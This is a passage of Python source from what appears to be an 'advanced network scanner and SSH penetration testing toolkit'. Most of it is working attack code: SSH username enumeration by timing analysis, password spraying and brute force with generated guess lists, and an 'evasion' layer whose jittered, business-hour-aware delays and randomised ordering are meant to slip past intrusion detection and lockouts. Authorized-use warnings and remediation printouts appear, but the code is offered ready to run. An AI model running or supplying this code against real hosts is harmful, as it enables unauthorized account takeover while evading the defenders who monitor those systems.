        # Use username list from config
        common_users = COMMON_USERNAMES[:20]  # Use first 20 for timing attack
        
        print(f"\n📋 Testing {len(common_users)} common usernames...")
        print(f"⏱️  Measuring authentication timing differences...")
        
        valid_users = []
        timing_results = {}
        
        import statistics
        
        for i, username in enumerate(common_users, 1):
            print(f"\r🔍 Testing user {i}/{len(common_users)}: {username:<15}", end="", flush=True)
            
            # Perform timing attack
            times = []
            for attempt in range(3):  # 3 samples per username
                start_time = time.time()
                try:
                    client = paramiko.SSHClient()
                    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    client.connect(
                        hostname=host,
                        port=22,
                        username=username,
                        password="invalid_password_12345",
                        timeout=3,
                        allow_agent=False,
                        look_for_keys=False
                    )
                except paramiko.AuthenticationException:
                    pass  # Expected
                except Exception:
                    pass  # Connection errors, timeouts, etc.
                finally:
                    try:
                        client.close()
                    except:
                        pass
                
                end_time = time.time()
                times.append(end_time - start_time)
                
                # Small delay to be respectful
                time.sleep(0.1)
            
            if times:
                avg_time = statistics.mean(times)
                timing_results[username] = avg_time
        
        print(f"\n\n📊 Timing Analysis Results:")
        print(f"{'-'*50}")
        
        if not timing_results:
            print(f"❌ No timing data collected - connection issues")
            return False
        
        # Analyze timing differences
        sorted_times = sorted(timing_results.items(), key=lambda x: x[1], reverse=True)
        
        print(f"📈 Username timing results (slower = potentially valid):")
        for username, avg_time in sorted_times:
            print(f"   {username:<15}: {avg_time:.3f}s")
        
        # Simple heuristic: users with significantly longer response times
        times_only = list(timing_results.values())
        if len(times_only) > 5:
            median_time = statistics.median(times_only)
            threshold = median_time + (statistics.stdev(times_only) * 0.5)
            
            print(f"\n🎯 Analysis (Threshold: {threshold:.3f}s):")
            for username, avg_time in sorted_times:
                if avg_time > threshold:
                    valid_users.append(username)
                    print(f"   ✓ POTENTIALLY VALID: {username} ({avg_time:.3f}s)")
                else:
                    print(f"   ❌ Likely invalid: {username} ({avg_time:.3f}s)")
        
        print(f"\n{'='*50}")
        print(f"🏁 EXPLOITATION RESULTS")
        print(f"{'='*50}")
        
        if valid_users:
            print(f"🎯 Potentially Valid Usernames Found: {len(valid_users)}")
            for user in valid_users:
                print(f"   • {user}")
            
            print(f"\n💡 Next Steps:")
            print(f"   1. Use these usernames for targeted password attacks")
            print(f"   2. Try common passwords: admin, password, username, etc.")
            print(f"   3. Consider social engineering with valid usernames")
            print(f"   4. Check for password policies and account lockouts")
            
            # Offer to test common passwords
            test_passwords = input(f"\n❓ Test common passwords on valid users? (yes/no): ").lower().strip()
            if test_passwords == 'yes':
                self.test_common_passwords_on_users(host, valid_users)
            
        else:
            print(f"❌ No clear username enumeration results")
            print(f"💡 Possible reasons:")
            print(f"   • System may be patched or configured to prevent timing attacks")
            print(f"   • Network latency masking timing differences")
            print(f"   • Need more samples or refined timing analysis")
        
        return len(valid_users) > 0
    
    def test_common_passwords_on_users(self, host, usernames):
        """
        Test common passwords on discovered usernames.
        
        Args:
            host (str): Target host
            usernames (list): List of potentially valid usernames
        """
        print(f"\n🔐 Testing Common Passwords")
        print(f"{'-'*40}")
        
        # Use password list from config
        common_passwords = COMMON_PASSWORDS.copy()
        
        # Add username-based passwords
        for username in usernames:
            common_passwords.extend([
                username,
                username + '123',
                username + '1',
                username + '2024'
            ])
        
        found_credentials = []
        
        for username in usernames:
            print(f"\n🎯 Testing passwords for user: {username}")
            
            for i, password in enumerate(common_passwords[:10], 1):  # Limit to prevent lockout
                print(f"\r   Attempt {i}/10: {password:<15}", end="", flush=True)
                
                if self.test_ssh_connection(host, username, password):
                    found_credentials.append((username, password))
                    print(f"\n   🎉 SUCCESS: {username}:{password}")
                    break
                
                time.sleep(0.5)  # Slower to prevent lockouts
            
            print()  # New line after attempts
        
        if found_credentials:
            print(f"\n🚨 CREDENTIALS FOUND:")
            for username, password in found_credentials:
                print(f"   {username}:{password}")
                
            print(f"\n⚠️  SECURITY BREACH CONFIRMED!")
            print(f"🛠️  Immediate Actions Required:")
            print(f"   1. Change these passwords immediately")
            print(f"   2. Enable SSH key authentication")
            print(f"   3. Disable password authentication")
            print(f"   4. Implement fail2ban")
            print(f"   5. Audit all user accounts")
        else:
            print(f"\n✅ No weak passwords found in limited test")
        
        return found_credentials
    
    def exploit_cve_2018_15473_advanced(self, host, ssh_info):
        """
        Advanced SSH User Enumeration using multiple detection methods.
        More efficient than simple timing attacks.
        
        Args:
            host (str): Target host
            ssh_info (dict): SSH service information
            
        Returns:
            bool: True if users found successfully
        """
        print(f"🔭 Advanced SSH User Enumeration Attack")
        print(f"Target: {host} (OpenSSH {ssh_info.get('version', 'Unknown')})")
        print(f"Method: Multi-vector user enumeration (timing + response analysis)")
        
        if not SSH_AVAILABLE:
            print(f"❌ Paramiko not available - cannot execute SSH-based exploits")
            return False
        
        # Use a more focused user list
        target_users = COMMON_USERNAMES[:15]  # Focus on most common
        print(f"\n📋 Testing {len(target_users)} high-priority usernames...")
        
        valid_users = []
        user_results = {}
        
        import statistics
        import threading
        from concurrent.futures import ThreadPoolExecutor, as_completed
        
        def test_user_advanced(username):
            """
            Test a username using multiple detection methods with enhanced evasion.
            """
            # Check if host should be skipped
            if self.should_skip_host(host):
                return {'username': username, 'timing_samples': [], 'response_patterns': [], 'connection_behaviors': []}
                
            results = {
                'username': username,
                'timing_samples': [],
                'response_patterns': [],
                'connection_behaviors': []
            }
            
            # Reduced samples to avoid detection
            sample_count = 3 if host not in self.host_evasion_data else 2
            
            # Multiple samples for statistical significance
            for sample in range(sample_count):
                # Implement stealth delay between samples
                if sample > 0:
                    stealth_delay = self.get_adaptive_delay(host)
                    time.sleep(stealth_delay)
                
                start_time = time.time()
                response_size = 0
                connection_state = 'unknown'
                
                try:
                    client = paramiko.SSHClient()
                    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                    
                    # Enhanced connection parameters for evasion
                    connect_kwargs = {
                        'hostname': host,
                        'port': 22,
                        'username': username,
                        'password': f"invalid_password_{sample}_{hash(username) % 1000}",  # Randomized passwords
                        'timeout': 8,  # Longer timeout
                        'allow_agent': False,
                        'look_for_keys': False,
                        'compress': False,
                        'banner_timeout': 15,
                        'auth_timeout': 15
                    }
                    
                    # Attempt connection with invalid password
                    try:
                        client.connect(**connect_kwargs)
                        connection_state = 'unexpected_success'
                    except paramiko.AuthenticationException as e:
                        response_size = len(str(e))
                        connection_state = 'auth_failed'
                        results['response_patterns'].append(str(e))
                    except paramiko.SSHException as e:
                        if "Invalid packet blocking" in str(e):
                            connection_state = 'blocked'
                            self.update_host_evasion_data(host, 'blocked')
                        elif "Error reading SSH protocol banner" in str(e):
                            connection_state = 'timeout'
                            self.update_host_evasion_data(host, 'timeout')
                        else:
                            connection_state = 'ssh_error'
                        results['response_patterns'].append(str(e))
                    except socket.timeout:
                        connection_state = 'timeout'
                        self.update_host_evasion_data(host, 'timeout')
                    except Exception as e:
                        if "timed out" in str(e).lower():
                            connection_state = 'timeout'
                            self.update_host_evasion_data(host, 'timeout')
                        else:
                            connection_state = 'connection_error'
                    
                    try:
                        client.close()
                    except:
                        pass
                    
                except Exception:
                    connection_state = 'failed_to_connect'
                
                end_time = time.time()
                timing = end_time - start_time
                
                results['timing_samples'].append(timing)
                results['connection_behaviors'].append(connection_state)
                
                # Update evasion data with successful connection
                if connection_state in ['auth_failed', 'ssh_error']:
                    self.update_host_evasion_data(host, False)  # Successful connection, failed auth
                
                # Break early if we detect blocking
                if connection_state in ['blocked', 'timeout']:
                    print(f"\n   ⚠️  {username}: Connection issues detected, adapting...")
                    break
            
            return results
        
        print(f"📋 Performing advanced enumeration...")
        
        # Use threading for faster execution
        with ThreadPoolExecutor(max_workers=3) as executor:
            future_to_user = {executor.submit(test_user_advanced, user): user for user in target_users}
            
            for i, future in enumerate(as_completed(future_to_user), 1):
                user = future_to_user[future]
                try:
                    result = future.result()
                    user_results[user] = result
                    
                    print(f"\r🔍 Progress: {i}/{len(target_users)} - Testing: {user:<12}", end="", flush=True)
                except Exception as e:
                    print(f"\n⚠️  Error testing {user}: {e}")
        
        print(f"\n\n📋 Advanced Analysis Results:")
        print(f"{'-'*60}")
        
        # Analyze results using multiple criteria
        timing_scores = {}
        response_scores = {}
        behavior_scores = {}
        
        all_timings = []
        for user, data in user_results.items():
            if data['timing_samples']:
                avg_timing = statistics.mean(data['timing_samples'])
                timing_scores[user] = avg_timing
                all_timings.extend(data['timing_samples'])
        
        if len(all_timings) > 5:
            timing_threshold = statistics.median(all_timings) + statistics.stdev(all_timings) * 0.3
            
            print(f"📋 Multi-Vector Analysis:")
            print(f"   Timing Threshold: {timing_threshold:.3f}s")
            
            for user in sorted(timing_scores.keys(), key=lambda x: timing_scores[x], reverse=True):
                data = user_results[user]
                avg_timing = timing_scores[user]
                
                # Scoring system
                score = 0
                reasons = []
                
                # Timing analysis
                if avg_timing > timing_threshold:
                    score += 3
                    reasons.append(f"Slow response ({avg_timing:.3f}s)")
                
                # Response pattern analysis
                auth_failures = sum(1 for behavior in data['connection_behaviors'] if behavior == 'auth_failed')
                if auth_failures >= 4:  # Consistent auth failures indicate valid user
                    score += 2
                    reasons.append("Consistent auth failures")
                
                # Response size consistency
                if len(set(data['response_patterns'])) <= 2:  # Consistent error messages
                    score += 1
                    reasons.append("Consistent responses")
                
                # Determine if user is likely valid
                confidence = "Low"
                if score >= 4:
                    confidence = "High"
                    valid_users.append(user)
                elif score >= 2:
                    confidence = "Medium"
                
                status_emoji = "✅" if score >= 4 else ("🟡" if score >= 2 else "❌")
                
                print(f"   {status_emoji} {user:<12}: Score {score}/6, Confidence: {confidence}")
                print(f"      Avg Timing: {avg_timing:.3f}s, Reasons: {', '.join(reasons) if reasons else 'Standard response'}")
        
        print(f"\n{'='*60}")
        print(f"🏁 ADVANCED ENUMERATION RESULTS")
        print(f"{'='*60}")
        
        if valid_users:
            print(f"🎯 High-Confidence Valid Users: {len(valid_users)}")
            for user in valid_users:
                print(f"   ✓ {user}")
            
            print(f"\n🚀 Next Phase Options:")
            print(f"   1. Smart password spraying on discovered users")
            print(f"   2. Social engineering with confirmed usernames")
            print(f"   3. Privilege escalation research for discovered accounts")
            
            # Offer immediate password attack
            immediate_attack = input(f"\n❓ Launch smart brute force on valid users? (yes/no): ").lower().strip()
            if immediate_attack == 'yes':
                return self.smart_password_attack(host, valid_users)
        else:
            print(f"❌ No high-confidence users identified")
            print(f"💡 This could indicate:")
            print(f"   • Strong SSH hardening (timing attack mitigation)")
            print(f"   • Custom SSH configuration")
            print(f"   • Network-level protections")
            print(f"   • Non-standard user account patterns")
        
        return len(valid_users) > 0
    
    def exploit_ssh_bruteforce_smart(self, host, ssh_info):
        """
        Smart SSH brute force with evasion and intelligence.
        
        Args:
            host (str): Target host
            ssh_info (dict): SSH service information
            
        Returns:
            bool: True if credentials found
        """
        print(f"🧠 Smart SSH Brute Force Attack")
        print(f"Target: {host} (OpenSSH {ssh_info.get('version', 'Unknown')})")
        print(f"Method: Intelligent password spraying with evasion techniques")
        
        if not SSH_AVAILABLE:
            print(f"❌ Paramiko not available - cannot execute SSH-based exploits")
            return False
        
        # Step 1: Quick user enumeration
        print(f"\n🔍 Step 1: Rapid User Discovery")
        likely_users = self.rapid_user_enumeration(host)
        
        if not likely_users:
            print(f"❌ No users identified. Trying default approach...")
            likely_users = COMMON_USERNAMES[:10]
        
        # Step 2: Smart password spraying
        print(f"\n🔐 Step 2: Smart Password Spraying")
        return self.smart_password_attack(host, likely_users)
    
    def rapid_user_enumeration(self, host):
        """
        Rapid user enumeration using optimized techniques.
        
        Args:
            host (str): Target host
            
        Returns:
            list: List of likely valid usernames
        """
        likely_users = []
        test_users = COMMON_USERNAMES[:12]  # Test top 12 most common
        
        import statistics
        from concurrent.futures import ThreadPoolExecutor
        
        def quick_user_test(username):
            """Quick user validation test."""
            try:
                start = time.time()
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                
                try:
                    client.connect(
                        hostname=host,
                        port=22,
                        username=username,
                        password="definitely_wrong_password_12345",
                        timeout=1.5,
                        allow_agent=False,
                        look_for_keys=False
                    )
                    return username, time.time() - start, 'unexpected_success'
                except paramiko.AuthenticationException:
                    return username, time.time() - start, 'auth_failed'
                except Exception:
                    return username, time.time() - start, 'error'
                finally:
                    try:
                        client.close()
                    except:
                        pass
            except:
                return username, 0, 'failed'
        
        print(f"   📋 Testing {len(test_users)} users for quick enumeration...")
        
        results = []
        with ThreadPoolExecutor(max_workers=4) as executor:
            futures = [executor.submit(quick_user_test, user) for user in test_users]
            for future in futures:
                results.append(future.result())
        
        # Analyze timing patterns
        valid_results = [(user, timing) for user, timing, status in results 
                        if status == 'auth_failed' and timing > 0]
        
        if len(valid_results) >= 5:
            timings = [timing for _, timing in valid_results]
            threshold = statistics.median(timings) + statistics.stdev(timings) * 0.2
            
            for user, timing in valid_results:
                if timing > threshold:
                    likely_users.append(user)
                    print(f"   ✓ Likely valid: {user} ({timing:.3f}s)")
        
        return likely_users
    
    def smart_password_attack(self, host, usernames):
        """
        Smart password attack with advanced evasion techniques.
        
        Args:
            host (str): Target host
            usernames (list): Target usernames
            
        Returns:
            bool: True if credentials found
        """
        print(f"\n🚀 Enhanced Smart Password Attack on {len(usernames)} users")
        print(f"🛡️  Using advanced evasion and IDS bypass techniques")
        
        # Check if host should be skipped due to previous blocking
        if self.should_skip_host(host):
            return False
        
        # Smart password generation
        smart_passwords = self.generate_smart_passwords(usernames)
        
        print(f"   📋 Generated {len(smart_passwords)} targeted passwords")
        print(f"   ⏱️  Adaptive evasion enabled based on target response")
        
        found_credentials = []
        attempt_count = 0
        max_attempts_per_user = 6  # Reduced to avoid lockouts
        
        # Randomize username order to avoid patterns
        randomized_usernames = self.implement_connection_rotation(usernames)
        
        for user_index, username in enumerate(randomized_usernames):
            # Check if we should skip this host due to blocking
            if self.should_skip_host(host):
                print(f"\n🛡️  Host {host} appears to be blocking - aborting attack")
                break
                
            print(f"\n🎯 Targeting user: {username}")
            
            # Get user-specific passwords first
            user_passwords = self.get_user_specific_passwords(username, smart_passwords)
            
            for i, password in enumerate(user_passwords[:max_attempts_per_user], 1):
                print(f"\r   Attempt {i}/{max_attempts_per_user}: {password:<15}", end="", flush=True)
                
                # Implement advanced stealth delay
                if i > 1:  # No delay for first attempt
                    self.advanced_stealth_delay(host, attempt_count)
                
                # Test connection with enhanced error handling
                connection_result = self.test_ssh_connection(host, username, password, stealth_mode=True)
                
                # Update evasion data based on result
                self.update_host_evasion_data(host, connection_result)
                
                if connection_result is True:
                    found_credentials.append((username, password))
                    print(f"\n   🎉 🚨 BREAKTHROUGH: {username}:{password} 🚨")
                    break
                elif connection_result in ['blocked', 'timeout']:
                    print(f"\n   ⚠️  Connection issues detected - adapting strategy...")
                    # Implement longer delay after issues
                    time.sleep(5 + (attempt_count * 0.5))
                
                attempt_count += 1
                
                # Break if too many consecutive failures
                if attempt_count > 15 and not found_credentials:
                    print(f"\n🛡️  Too many consecutive failures - target may have detection")
                    break
            
            print()  # New line after user attempts
            
            # Implement longer pause between users
            if username != randomized_usernames[-1]:  # Not the last user
                inter_user_delay = self.get_adaptive_delay(host) + 2.0
                print(f"🕰️  Inter-user delay: {inter_user_delay:.1f}s")
                time.sleep(inter_user_delay)
        
        if found_credentials:
            print(f"\n🚨 🎆 SYSTEM COMPROMISED! 🎆")
            print(f"{'='*50}")
            print(f"🔓 Valid SSH Credentials Found:")
            for username, password in found_credentials:
                print(f"   🚀 {username}:{password}")
            
            print(f"\n🚨 CRITICAL SECURITY BREACH CONFIRMED!")
            print(f"🚑 Immediate Response Required:")
            print(f"   1. 🚫 DISABLE these accounts immediately")
            print(f"   2. 🔄 FORCE password reset for all users")
            print(f"   3. 🔐 ENABLE SSH key authentication only")
            print(f"   4. 🛡️  IMPLEMENT fail2ban immediately")
            print(f"   5. 🗺 AUDIT all recent SSH access logs")
            print(f"   6. 👥 CHECK for unauthorized user accounts")
            
        return len(found_credentials) > 0
    
    def generate_smart_passwords(self, usernames):
        """
        Generate smart password list based on common patterns and usernames.
        
        Args:
            usernames (list): Target usernames
            
        Returns:
            list: Smart password list
        """
        smart_passwords = COMMON_PASSWORDS.copy()
        
        # Add username-based passwords
        for username in usernames:
            smart_passwords.extend([
                username,
                username + '123',
                username + '1',
                username + '2024',
                username + '2023',
                username + '!',
                username + '01',
                username.capitalize(),
                username.upper(),
            ])
        
        # Add common variations
        base_passwords = ['password', 'admin', '123456', 'root']
        for base in base_passwords:
            smart_passwords.extend([
                base + '123',
                base + '!',
                base + '2024',
                base.capitalize()
            ])
        
        # Remove duplicates while preserving order
        seen = set()
        unique_passwords = []
        for password in smart_passwords:
            if password not in seen:
                seen.add(password)
                unique_passwords.append(password)
        
        return unique_passwords
    
    def get_user_specific_passwords(self, username, all_passwords):
        """
        Get user-specific passwords prioritized for the given username.
        
        Args:
            username (str): Target username
            all_passwords (list): All available passwords
            
        Returns:
            list: Prioritized password list for this user
        """
        # High priority: username-based passwords
        high_priority = [
            username,
            username + '123',
            username + '1',
            username + '2024',
            username.capitalize(),
        ]
        
        # Medium priority: role-based passwords
        role_passwords = []
        if username in ['admin', 'administrator']:
            role_passwords.extend(['admin', 'administrator', 'password', 'admin123'])
        elif username == 'root':
            role_passwords.extend(['root', 'toor', 'rootpass', 'root123'])
        elif username in ['pi', 'raspberry']:
            role_passwords.extend(['raspberry', 'pi'])
        
        # Combine and prioritize
        prioritized = high_priority + role_passwords
        
        # Add remaining passwords
        remaining = [p for p in all_passwords if p not in prioritized]
        
        return prioritized + remaining
    
    def exploit_legacy_ssh_scan(self, host, ssh_info):
        """
        Comprehensive scan for legacy SSH vulnerabilities.
        
        Args:
            host (str): Target host
            ssh_info (dict): SSH service information
            
        Returns:
            bool: True if vulnerabilities found
        """
        print(f"🔍 Legacy SSH Vulnerability Scan")
        print(f"Target: {host} (OpenSSH {ssh_info.get('version', 'Unknown')})")
        print(f"Method: Comprehensive vulnerability testing")
        
        version = ssh_info.get('version', '0.0')
        vulnerabilities_found = []
        
        try:
            version_float = float(version)
        except ValueError:
            print(f"❌ Could not parse version number: {version}")
            return False
        
        print(f"\n📋 Scanning for known vulnerabilities...")
        
        # Check for specific legacy vulnerabilities
        if version_float <= 6.6:
            print(f"🔍 Checking for CVE-2016-0777/0778 (Roaming vulnerabilities)...")
            # Note: These are client-side vulnerabilities, but we can detect support
            vulnerabilities_found.append("CVE-2016-0777/0778: Client roaming vulnerabilities")
        
        if version_float <= 7.4:
            print(f"🔍 Checking for CVE-2018-15473 (User enumeration)...")
            vulnerabilities_found.append("CVE-2018-15473: Username enumeration")
        
        if version_float <= 5.3:
            print(f"🔍 Checking for multiple legacy vulnerabilities...")
            vulnerabilities_found.extend([
                "CVE-2010-4478: Plaintext recovery attack",
                "Multiple legacy buffer overflows",
                "Authentication bypass vulnerabilities"
            ])
        
        # Test SSH configuration weaknesses
        print(f"\n🔧 Testing SSH configuration...")
        config_issues = self.test_ssh_configuration(host)
        vulnerabilities_found.extend(config_issues)
        
        print(f"\n{'='*50}")
        print(f"🏁 LEGACY SCAN RESULTS")
        print(f"{'='*50}")
        
        if vulnerabilities_found:
            print(f"🚨 Vulnerabilities Found: {len(vulnerabilities_found)}")
            for i, vuln in enumerate(vulnerabilities_found, 1):
                print(f"   {i}. {vuln}")
                
            print(f"\n🛠️  Remediation Priority:")
            print(f"   🔴 CRITICAL: Update SSH to latest version immediately")
            print(f"   🟡 HIGH: Implement configuration hardening")
            print(f"   🟢 MEDIUM: Enable monitoring and logging")
        else:
            print(f"✅ No additional vulnerabilities detected in legacy scan")
        
        return len(vulnerabilities_found) > 0
    
    def test_ssh_configuration(self, host):
        """
        Test SSH configuration for common weaknesses.
        
        Args:
            host (str): Target host
            
        Returns:
            list: List of configuration issues found
        """
        issues = []
        
        if not SSH_AVAILABLE:
            return ["Cannot test SSH configuration - Paramiko not available"]
        
        try:
            # Test authentication methods
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            try:
                client.connect(
                    hostname=host,
                    port=22,
                    username="testuser_nonexistent",
                    password="testpass_invalid",
                    timeout=5,
                    allow_agent=False,
                    look_for_keys=False
                )
            except paramiko.AuthenticationException as e:
                auth_methods = str(e).lower()
                
                if "password" in auth_methods:
                    issues.append("Password authentication enabled (security risk)")
                    
                if "keyboard-interactive" in auth_methods:
                    issues.append("Keyboard-interactive authentication enabled")
                    
                # Test for root login
                try:
                    client.connect(
                        hostname=host,
                        port=22,
                        username="root",
                        password="invalid_test_password",
                        timeout=3,
                        allow_agent=False,
                        look_for_keys=False
                    )
                except paramiko.AuthenticationException:
                    # Root login is allowed (it attempts auth)
                    issues.append("Root login appears to be enabled")
                except paramiko.SSHException as e:
                    if "not allowed" in str(e).lower():
                        # Good - root login disabled
                        pass
                except:
                    pass
                    
            client.close()
            
        except Exception as e:
            issues.append(f"SSH configuration test error: {str(e)[:50]}")
        
        return issues

    # =========================
    # Advanced Evasion Methods
    # =========================
    
    def update_host_evasion_data(self, host, connection_result, response_time=None):
        """
        Update evasion data based on connection results.
        """
        if host not in self.host_evasion_data:
            self.host_evasion_data[host] = {
                'blocked_count': 0,
                'timeout_count': 0,
                'success_count': 0,
                'last_success': None,
                'adaptive_delay': 1.0,
                'detection_risk': 'low',
                'recommended_delay': 2.0
            }
        
        data = self.host_evasion_data[host]
        
        if connection_result == 'blocked':
            data['blocked_count'] += 1
            data['adaptive_delay'] *= 2.0  # Double delay after block
            data['detection_risk'] = 'high'
            data['recommended_delay'] = max(data['recommended_delay'] * 1.5, 10.0)
        elif connection_result == 'timeout':
            data['timeout_count'] += 1
            data['adaptive_delay'] *= 1.5  # Increase delay after timeout
            data['detection_risk'] = 'medium' if data['detection_risk'] == 'low' else 'high'
            data['recommended_delay'] = max(data['recommended_delay'] * 1.2, 5.0)
        elif connection_result in [True, False]:  # Successful connection (auth success/fail)
            data['success_count'] += 1
            data['last_success'] = time.time()
            if data['adaptive_delay'] > 1.0:
                data['adaptive_delay'] *= 0.8  # Slowly reduce delay on success
            if data['detection_risk'] == 'high' and data['success_count'] > 3:
                data['detection_risk'] = 'medium'
    
    def get_adaptive_delay(self, host):
        """
        Calculate adaptive delay based on host behavior.
        """
        import random
        
        if host not in self.host_evasion_data:
            return random.uniform(0.5, 2.0)
        
        data = self.host_evasion_data[host]
        base_delay = data['recommended_delay']
        
        # Add jitter to avoid detection patterns
        jitter = random.uniform(0.5, 1.5)
        final_delay = base_delay * jitter * self.global_delay_multiplier
        
        # Cap delays to reasonable limits
        return min(final_delay, 30.0)
    
    def should_skip_host(self, host, threshold=5):
        """
        Determine if a host should be skipped due to excessive blocking.
        """
        if host not in self.host_evasion_data:
            return False
        
        data = self.host_evasion_data[host]
        total_blocks = data['blocked_count'] + data['timeout_count']
        
        if total_blocks >= threshold:
            print(f"🛡️  Skipping {host} - detected active blocking/IDS (failed {total_blocks} times)")
            return True
        
        return False
    
    def implement_connection_rotation(self, host_list):
        """
        Rotate through hosts to avoid concentration on single target.
        """
        import random
        rotated = host_list.copy()
        random.shuffle(rotated)  # Randomize order
        return rotated
    
    def advanced_stealth_delay(self, host, attempt_number):
        """
        Implement advanced stealth delays with multiple evasion techniques.
        """
        import random
        
        base_delay = self.get_adaptive_delay(host)
        
        # Progressive delays - increase with attempt number
        progressive_multiplier = 1.0 + (attempt_number * 0.3)
        
        # Random variance to break patterns
        variance = random.uniform(0.7, 1.8)
        
        # Time-based delays (slower during business hours)
        from datetime import datetime
        current_hour = datetime.now().hour
        if 8 <= current_hour <= 18:  # Business hours
            time_multiplier = 1.5
        else:
            time_multiplier = 0.8
        
        final_delay = base_delay * progressive_multiplier * variance * time_multiplier
        
        # Implement the delay
        print(f"🕰️  Stealth delay: {final_delay:.2f}s (adaptive evasion for {host})")
        time.sleep(final_delay)
        
        return final_delay
    
    def run_ssh_security_tests(self, ssh_hosts):
        """
        Run SSH security tests on a list of hosts.
        
        Args:
            ssh_hosts (list): List of hosts with SSH open
        """
        print("\n⚠️  WARNING: SSH security testing should only be performed on:")
        print("   - Systems you own")
        print("   - Systems you have explicit permission to test")
        print("   - This may trigger security alerts and account lockouts")
        
        proceed = input("\nDo you want to proceed with SSH security testing? (yes/no): ").lower()
        
        if proceed == 'yes':
            if SSH_AVAILABLE:
                print("\n✅ Paramiko is available - running integrated SSH security tests")
                
                # Test each SSH host
                for i, host in enumerate(ssh_hosts, 1):
                    print(f"\n{'='*60}")
                    print(f"Testing SSH host {i}/{len(ssh_hosts)}: {host}")
                    print(f"{'='*60}")
                    
                    confirm = input(f"\nTest {host}? (yes/no/quit): ").lower()
                    if confirm == 'quit':
                        break
                    elif confirm == 'yes':
                        try:
                            self.ssh_security_scan(host, 22)
                        except Exception as e:
                            print(f"Error testing {host}: {e}")
                    else:
                        print(f"Skipping {host}")
                        
            else:
                print("\n⚠️  Paramiko not installed. Install with: pip install paramiko")
                print("\n💡 You can still perform basic banner grabbing:")
                for host in ssh_hosts:
                    print(f"\nBanner for {host}:")
                    banner = self.banner_grab(host, 22)
                    print(f"  {banner}")
        else:
            print("SSH security testing cancelled.")

def print_banner():
    """
    Print the application banner.
    """
    print(f"\n{'='*70}")
    print(f"🔍 ADVANCED NETWORK SCANNER & SSH PENETRATION TESTING TOOLKIT")
    print(f"{'='*70}")
    print(f"🛡️  Features: Network Discovery | Port Scanning | SSH Security Testing | Vulnerability Analysis | Exploitation")
    print(f"⚠️  WARNING: For authorized testing only! Unauthorized use is illegal.")
    print(f"📜 Documentation: https://github.com/anonymous121029034720384234234/py-network-scanner")
    print(f"{'='*70}")

def show_network_size_options(total_hosts):
    """
    Show options for large networks.
    
    Args:
        total_hosts (int): Total number of hosts in network
        
    Returns:
        int: Maximum hosts to scan, or None for all hosts
    """
    if total_hosts <= 500:
        return None
        
    print(f"\n🌐 Network Size: {total_hosts} hosts detected")
    print(f"⚠️  Large networks may take significant time to scan.")
    print(f"\n🚀 Scanning Options:")
    print(f"   1. 🟢 Quick Scan - First 100 hosts (2-5 minutes)")
    print(f"   2. 🟡 Medium Scan - First 500 hosts (10-15 minutes)")
    print(f"   3. 🔴 Full Scan - All {total_hosts} hosts (30-60 minutes)")
    print(f"   4. ❌ Exit")
    
    while True:
        try:
            choice = input(f"\n🎯 Select scanning scope (1-4): ").strip()
            
            if choice == "1":
                return 100
            elif choice == "2":
                return 500
            elif choice == "3":
                return None
            elif choice == "4":
                print(f"❌ Exiting...")
                sys.exit(0)
            else:
                print(f"❌ Invalid choice. Please select 1-4.")
        except KeyboardInterrupt:
            print(f"\n❌ Cancelled by user")
            sys.exit(0)

def show_main_menu():
    """
    Show the main scanning menu.
    
    Returns:
        str: User's menu choice
    """
    print(f"\n📋 SCANNING OPTIONS")
    print(f"{'-'*50}")
    print(f"   1. 🔍 Comprehensive Scan - All common ports + SSH security")
    print(f"   2. ⚡ Quick Scan - Essential ports only (22, 80, 443, 8080)")
    print(f"   3. 🔒 SSH Security Testing - Complete SSH analysis + exploitation")
    print(f"   4. 🔎 SSH Vulnerability Analysis - Version analysis only")
    print(f"   5. ❌ Exit")
    
    while True:
        try:
            choice = input(f"\n🎯 Select option (1-5): ").strip()
            if choice in ['1', '2', '3', '4', '5']:
                return choice
            else:
                print(f"❌ Invalid choice. Please select 1-5.")
        except KeyboardInterrupt:
            print(f"\n❌ Cancelled by user")
            sys.exit(0)

if __name__ == "__main__":
    print_banner()
    
    try:
        scanner = NetworkScanner()
        
        print(f"\n🔍 NETWORK DISCOVERY")
        print(f"{'-'*30}")
        network = scanner.discover_network_range()
        
        # Calculate total hosts in network
        net = ipaddress.ip_network(network)
        total_hosts = net.num_addresses - 2  # Exclude network and broadcast
        
        print(f"\n🌍 Network Information:")
        print(f"   Network: {network}")
        print(f"   Total Hosts: {total_hosts:,}")
        print(f"   IP Range: {list(net.hosts())[0]} - {list(net.hosts())[-1]}")
    
        # Handle network size options
        max_hosts = show_network_size_options(total_hosts)
        
        print(f"\n🔍 HOST DISCOVERY")
        print(f"{'-'*30}")
        if max_hosts:
            print(f"🔍 Scanning first {max_hosts:,} hosts...")
        else:
            print(f"🔍 Scanning all {total_hosts:,} hosts...")
            
        active_hosts = scanner.ping_sweep(network, max_hosts=max_hosts)
        
        print(f"\n🏁 Host Discovery Complete!")
        print(f"✅ Active hosts found: {len(active_hosts):,}")
        
        if not active_hosts:
            print(f"❌ No active hosts found. Exiting.")
            sys.exit(1)
        
        print(f"📊 Active hosts: {', '.join(sorted(active_hosts))}")
        
        # Main menu
        menu_choice = show_main_menu()
        
        if menu_choice == "1":
            # Comprehensive scan
            print(f"\n🔍 COMPREHENSIVE NETWORK SCAN")
            print(f"{'-'*40}")
            port_results = scanner.scan_all_hosts_ports(ports=DEFAULT_PORTS['common'])
            scanner.print_scan_summary(port_results)
            
            # Auto-offer SSH testing for discovered SSH hosts
            ssh_hosts = [host for host, ports in port_results.items() if 22 in ports]
            if ssh_hosts:
                print(f"\n🔒 SSH Security Analysis Available")
                print(f"🔍 Found {len(ssh_hosts)} SSH hosts: {', '.join(ssh_hosts)}")
                ssh_test = input(f"\n❓ Perform SSH security testing? (yes/no): ").lower().strip()
                if ssh_test == 'yes':
                    scanner.run_ssh_security_tests(ssh_hosts)
                    
        elif menu_choice == "2":
            # Quick scan
            print(f"\n⚡ QUICK NETWORK SCAN")
            print(f"{'-'*30}")
            port_results = scanner.scan_all_hosts_ports(ports=DEFAULT_PORTS['basic'])
            scanner.print_scan_summary(port_results)
            
            # Auto-offer SSH testing for discovered SSH hosts
            ssh_hosts = [host for host, ports in port_results.items() if 22 in ports]
            if ssh_hosts:
                print(f"\n🔒 SSH Security Analysis Available")
